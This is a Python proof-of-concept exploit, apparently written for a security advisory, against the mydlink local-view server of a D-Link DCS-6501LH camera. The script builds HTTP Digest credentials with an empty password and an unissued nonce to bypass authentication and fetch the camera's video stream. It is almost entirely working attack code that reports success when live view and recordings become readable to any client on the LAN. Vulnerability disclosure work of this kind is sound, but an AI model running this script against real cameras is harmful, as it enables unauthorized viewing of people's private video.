#!/usr/bin/env python3
"""PoC: D-Link DCS-6501LH V3.03.02 - mydlink local-view server (TCP 8088) accepts HTTP Digest
with an EMPTY password while the device token has not been delivered by the device agent.

  python3 poc.py <camera-ip> [port=8088]

Read-only: three GET requests, no configuration is changed.
Condition: the camera was bound to a mydlink account (the server is only started then) and the
device agent has not signed in to the cloud since the server started (for example no Internet).
"""
import hashlib
import re
import socket
import sys

REALM = "default@host.com"


def md5(text):
    return hashlib.md5(text.encode()).hexdigest()


def request(ip, port, auth=None):
    """One HTTP/1.0 GET; returns (status line, headers, body length) or raises OSError."""
    s = socket.create_connection((ip, port), timeout=10)
    s.settimeout(15)
    text = "GET /init_0.mp4 HTTP/1.0\r\nHost: %s\r\n" % ip
    if auth:
        text += "Authorization: Digest %s\r\n" % auth
    s.sendall((text + "\r\n").encode())
    data = b""
    while True:
        try:
            chunk = s.recv(65536)
        except socket.timeout:
            break
        if not chunk:
            break
        data += chunk
    s.close()
    head, _, body = data.partition(b"\r\n\r\n")
    lines = head.decode("latin-1").split("\r\n")
    return lines[0], lines[1:], len(body)


def digest(username, password, nonce, uri, method="GET"):
    ha1 = md5("%s:%s:%s" % (username, REALM, password))
    ha2 = md5("%s:%s" % (method, uri))
    response = md5("%s:%s:%s" % (ha1, nonce, ha2))
    return 'username="%s", realm="%s", nonce="%s", uri="%s", response="%s"' % (
        username, REALM, nonce, uri, response)


def main():
    if len(sys.argv) < 2:
        sys.exit(__doc__)
    ip, port = sys.argv[1], int(sys.argv[2]) if len(sys.argv) > 2 else 8088
    print("target: mydlink local-view server, TCP %d" % port)

    # step 0: is the local-view server there at all?
    print("\n[step 0] GET /init_0.mp4 without credentials")
    try:
        status, headers, _ = request(ip, port)
    except OSError as exc:
        print("   no connection: %s" % exc)
        print("\n[result] port closed: the local-view server does not run (camera not bound to a"
              " mydlink account, or no device certificate). Nothing is exposed.")
        return 1
    print("   %s" % status)
    challenge = " ".join(h for h in headers if h.lower().startswith("www-authenticate"))
    print("   %s" % challenge)
    if " 401 " not in status or "nonce=" not in challenge:
        print("\n[result] unexpected answer, not the server of this advisory.")
        return 1
    nonce = re.search(r'nonce="([^"]*)"', challenge).group(1)

    # step 1: the same request with Digest credentials computed for an EMPTY password
    print("\n[step 1] same request, Digest credentials for an empty password")
    auth = digest("anonymous", "", nonce, "/init_0.mp4")
    print("   Authorization: Digest %s" % auth)
    status, headers, length = request(ip, port, auth)
    print("   %s" % status)
    for h in headers:
        if h.split(":")[0].lower() in ("content-type", "content-length"):
            print("   %s" % h)
    print("   %d bytes of body received" % length)

    # step 2: the server's nonce is never checked
    print("\n[step 2] same credentials with a nonce that the server never issued")
    status2, _, _ = request(ip, port, digest("anonymous", "", "0" * 32, "/init_0.mp4"))
    print("   %s" % status2)

    print()
    if " 200 " in status or " 404 " in status:
        print("[result] AUTHENTICATION BYPASSED: the server accepted an empty password (%s)." % status)
        print("         Any client on the LAN can read the live view (init.mp4, live.m3u8, .ts)"
              " and the recordings of this camera.")
        return 0
    print("[result] not accepted (%s): the device token has been delivered, the window is closed." % status)
    return 2


if __name__ == "__main__":
    sys.exit(main())
